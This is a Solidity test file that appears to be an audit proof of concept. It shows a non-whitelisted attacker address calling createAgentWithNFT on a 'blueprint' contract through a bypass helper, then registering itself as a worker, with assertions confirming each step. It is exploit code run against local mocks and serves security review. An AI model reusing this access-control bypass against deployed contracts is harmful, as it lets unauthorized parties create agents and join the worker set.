// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L15_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker;
    bytes32 internal pid;

    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "https://app.crestal.network";

    function _setup() private {
        attacker = address(0xBEEF);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        pid = keccak256("exploit-project");
    }

    function exploit() internal override {
        _setup();
        _attacker(attacker);
        _impact("token_decimals", 18);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            PROPOSAL,
            attacker,
            SERVER,
            uint256(1)
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "agent not created for attacker");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) {
                found = true;
                break;
            }
        }
        assertTrue(found, "attacker not registered as worker");
    }
}
